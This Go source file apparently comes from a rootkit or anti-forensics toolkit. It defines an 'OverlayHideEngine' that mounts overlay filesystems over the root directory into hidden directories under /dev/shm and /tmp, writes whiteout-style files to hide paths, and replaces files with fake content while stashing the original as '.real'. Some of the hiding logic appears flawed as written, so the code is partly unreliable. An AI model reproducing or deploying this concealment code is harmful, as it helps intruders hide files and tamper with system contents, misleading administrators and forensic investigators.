package core

import (
	"fmt"
	"os"
	"sync"
	"syscall"
	"time"
)

type OverlayHideEngine struct {
	mu          sync.RWMutex
	running     bool
	stopCh      chan struct{}
	mounts      []string
	hiddenPaths []string
	operations  int64
	lastOp      time.Time
}

var GlobalOverlayHide *OverlayHideEngine

func InitOverlayHideEngine() *OverlayHideEngine {
	o := &OverlayHideEngine{stopCh: make(chan struct{})}
	GlobalOverlayHide = o
	return o
}

func (oh *OverlayHideEngine) Start() {
	oh.mu.Lock()
	defer oh.mu.Unlock()
	if oh.running {
		return
	}
	oh.running = true
}

func (oh *OverlayHideEngine) Stop() {
	close(oh.stopCh)
	oh.mu.Lock()
	oh.running = false
	oh.mu.Unlock()
}

func (oh *OverlayHideEngine) MountOverlay(lower, upper, work, merged string) error {
	os.MkdirAll(upper, 0755)
	os.MkdirAll(work, 0755)
	os.MkdirAll(merged, 0755)

	options := fmt.Sprintf("lowerdir=%s,upperdir=%s,workdir=%s", lower, upper, work)
	err := syscall.Mount("overlay", merged, "overlay", 0, options)
	if err != nil {
		return err
	}

	oh.mu.Lock()
	oh.mounts = append(oh.mounts, merged)
	oh.operations++
	oh.lastOp = time.Now()
	oh.mu.Unlock()

	return nil
}

func (oh *OverlayHideEngine) HideFileUnder(path string) error {
	hideDir := "/dev/shm/.hide" + fmt.Sprintf("%d", time.Now().UnixNano())
	os.MkdirAll(hideDir, 0755)

	tempDir := "/tmp/.overlay" + fmt.Sprintf("%d", time.Now().UnixNano())
	os.MkdirAll(tempDir, 0755)
	workDir := tempDir + "/work"
	os.MkdirAll(workDir, 0755)

	parentDir := "/"
	mergedDir := hideDir

	err := oh.MountOverlay(parentDir, tempDir, workDir, mergedDir)
	if err != nil {
		return err
	}

	whiteoutPath := mergedDir + path + ".wh._"
	os.WriteFile(whiteoutPath, []byte(""), 0644)

	oh.mu.Lock()
	oh.hiddenPaths = append(oh.hiddenPaths, path)
	oh.operations++
	oh.lastOp = time.Now()
	oh.mu.Unlock()

	return nil
}

func (oh *OverlayHideEngine) ReplaceFile(path, content string) error {
	f, err := os.Create(path)
	if err != nil {
		return err
	}
	defer f.Close()

	_, err = f.WriteString(content)
	if err != nil {
		return err
	}

	oh.mu.Lock()
	oh.hiddenPaths = append(oh.hiddenPaths, path)
	oh.operations++
	oh.lastOp = time.Now()
	oh.mu.Unlock()

	return nil
}

func (oh *OverlayHideEngine) ReplaceFileWithFake(path, fakeContent string) error {
	realPath := path + ".real"
	os.Rename(path, realPath)
	return oh.ReplaceFile(path, fakeContent)
}

func (oh *OverlayHideEngine) UnmountAll() {
	oh.mu.RLock()
	mounts := make([]string, len(oh.mounts))
	copy(mounts, oh.mounts)
	oh.mu.RUnlock()

	for _, m := range mounts {
		syscall.Unmount(m, syscall.MNT_DETACH)
		os.RemoveAll(m)
	}
}

func (oh *OverlayHideEngine) GetStats() map[string]interface{} {
	oh.mu.RLock()
	defer oh.mu.RUnlock()
	return map[string]interface{}{
		"running":      oh.running,
		"mounts":       len(oh.mounts),
		"hidden_paths": len(oh.hiddenPaths),
		"operations":   oh.operations,
		"last_op":      oh.lastOp,
	}
}
